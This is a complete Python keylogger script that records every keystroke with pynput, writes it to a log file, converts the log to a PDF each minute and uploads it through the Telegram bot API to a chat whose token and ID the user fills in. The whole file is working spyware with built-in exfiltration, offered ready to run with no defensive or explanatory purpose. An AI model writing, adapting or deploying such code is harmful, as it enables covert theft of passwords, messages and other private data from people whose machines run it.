from pynput.keyboard import Listener
from fpdf import FPDF
import requests
import time

log_file = "log.txt"
pdf_file = "keylog_output.pdf"

# Step 1: Write pressed keys to file
def write_to_file(key):
    letter = str(key).replace("'", "")
    if letter == 'Key.space':
        letter = ' '
    elif letter == 'Key.enter':
        letter = '\n'
    elif "Key." in letter:
        letter = ''
    
    with open(log_file, 'a') as f:
        f.write(letter)

# Step 2: Convert log.txt to PDF
def convert_to_pdf(txt_file, output_file):
    pdf = FPDF()
    pdf.add_page()
    pdf.set_font("Arial", size=12)
    
    with open(txt_file, 'r') as f:
        for line in f:
            pdf.cell(200, 10, txt=line.strip(), ln=True)
    
    pdf.output(output_file)

# Step 3: Send PDF to Telegram
def send_to_telegram(file_path, bot_token, chat_id):
    url = f"https://api.telegram.org/bot{bot_token}/sendDocument"
    with open(file_path, 'rb') as f:
        data = {"chat_id": chat_id}
        files = {"document": f}
        response = requests.post(url, data=data, files=files)
        print("Sent to Telegram:", response.status_code)

# Step 4: Run listener & send every 1 minute
def main():
    def on_press(key):
        write_to_file(key)

    with Listener(on_press=on_press) as listener:
        while True:
            time.sleep(60)  # msg wait for 60 seconds
            convert_to_pdf(log_file, pdf_file)
            send_to_telegram(
                pdf_file,
                "Give your own Bot Token",  #<<------------------- yours own bot token
                "Give your own Bot Id   "   #<<--------------------yours own telegram bot id
            )
            open(log_file, 'w').close()

main()